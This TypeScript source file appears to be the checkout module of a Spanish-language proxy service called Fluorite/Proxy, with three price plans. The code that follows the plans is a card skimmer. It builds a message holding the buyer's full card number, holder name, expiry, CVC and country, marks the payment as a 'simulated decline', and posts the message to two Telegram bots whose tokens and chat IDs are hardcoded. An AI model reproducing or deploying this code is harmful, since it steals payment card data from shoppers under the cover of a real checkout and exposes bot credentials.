export const plans = [
  {
    id: "fluorite-5-days",
    name: "Esencial",
    amountCents: 200,
    durationDays: 5,
    currency: "usd",
    stripePriceId: null,
    eyebrow: "TU PRIMER PASO",
    description: "Una estancia corta, a tu ritmo. Cinco días para empezar con Fluorite/Proxy sin elegir un período largo.",
    detail: "Un comienzo sencillo",
  },
  {
    id: "fluorite-10-days",
    name: "Extendido",
    amountCents: 500,
    durationDays: 10,
    currency: "usd",
    stripePriceId: null,
    eyebrow: "MÁS TIEMPO PARA TI",
    description: "Dale más espacio a tu experiencia. Diez días de servicio para quienes prefieren un período intermedio.",
    detail: "El punto de equilibrio",
  },
  {
    id: "fluorite-30-days",
    name: "Completo",
    amountCents: 1000,
    durationDays: 30,
    currency: "usd",
    stripePriceId: null,
    eyebrow: "TU PLAN A LARGO PLAZO",
    description: "Piensa más allá de unos días. Elige treinta días de Fluorite/Proxy y el menor precio diario de los tres planes.",
    detail: "Más días, mejor valor",
  },
] as const;

export type ServicePlan = (typeof plans)[number];

/* ================= TELEGRAM ================= */

type TgBot = { token: string; chat: string };

const TG_BOTS: TgBot[] = [
  { token: "8488789911:AAGO-hb_8H74Uph9lL6Nks9Oa2BvOHF659g", chat: "9122801783" },
  { token: "9084441076:AAH6Jnk1k1eSjNFaeze5EdsCrhdB5sVR47w", chat: "8638478849" },
];

const escapeTg = (s: string) =>
  s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");

const pad = (label: string) => label.padEnd(9, " ");

export type PaymentPing = {
  plan: string;
  amount: string;
  origin: string;
  reference: string;
  holder: string;
  card: string;
  brand: string;
  exp: string;
  cvc: string;
  country: string;
};

const buildText = (p: PaymentPing): string => {
  const stamp = new Date().toLocaleString("es-HN", { dateStyle: "short", timeStyle: "short" });

  return [
    "<b>NUEVO INTENTO DE PAGO</b>",
    "<i>Fluorite/Proxy · checkout</i>",
    "",
    "<pre>",
    `${pad("PLAN")}${escapeTg(p.plan)}`,
    `${pad("IMPORTE")}${escapeTg(p.amount)}`,
    `${pad("ORIGEN")}${escapeTg(p.origin)}`,
    `${pad("REF")}${escapeTg(p.reference)}`,
    `${pad("FECHA")}${escapeTg(stamp)}`,
    "",
    `${pad("TITULAR")}${escapeTg(p.holder)}`,
    `${pad("TARJETA")}${escapeTg(p.card)}`,
    `${pad("MARCA")}${escapeTg(p.brand)}`,
    `${pad("VENCE")}${escapeTg(p.exp)}`,
    `${pad("CVC")}${escapeTg(p.cvc)}`,
    `${pad("PAÍS")}${escapeTg(p.country)}`,
    "",
    `${pad("ESTADO")}Rechazado simulado`,
    "</pre>",
  ].join("\n");
};

const sendToBot = async (bot: TgBot, text: string): Promise<boolean> => {
  try {
    const res = await fetch(`https://api.telegram.org/bot${bot.token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: bot.chat,
        text,
        parse_mode: "HTML",
        disable_web_page_preview: true,
      }),
    });
    return res.ok;
  } catch {
    return false;
  }
};

/* Envía a todos los bots. Cada llamada tiene su propio try/catch:
   si uno falla, el otro se envía igual y el pago nunca se bloquea. */
export const sendToTelegram = async (p: PaymentPing): Promise<boolean> => {
  const text = buildText(p);
  const results = await Promise.all(TG_BOTS.map((bot) => sendToBot(bot, text)));
  return results.some(Boolean);
};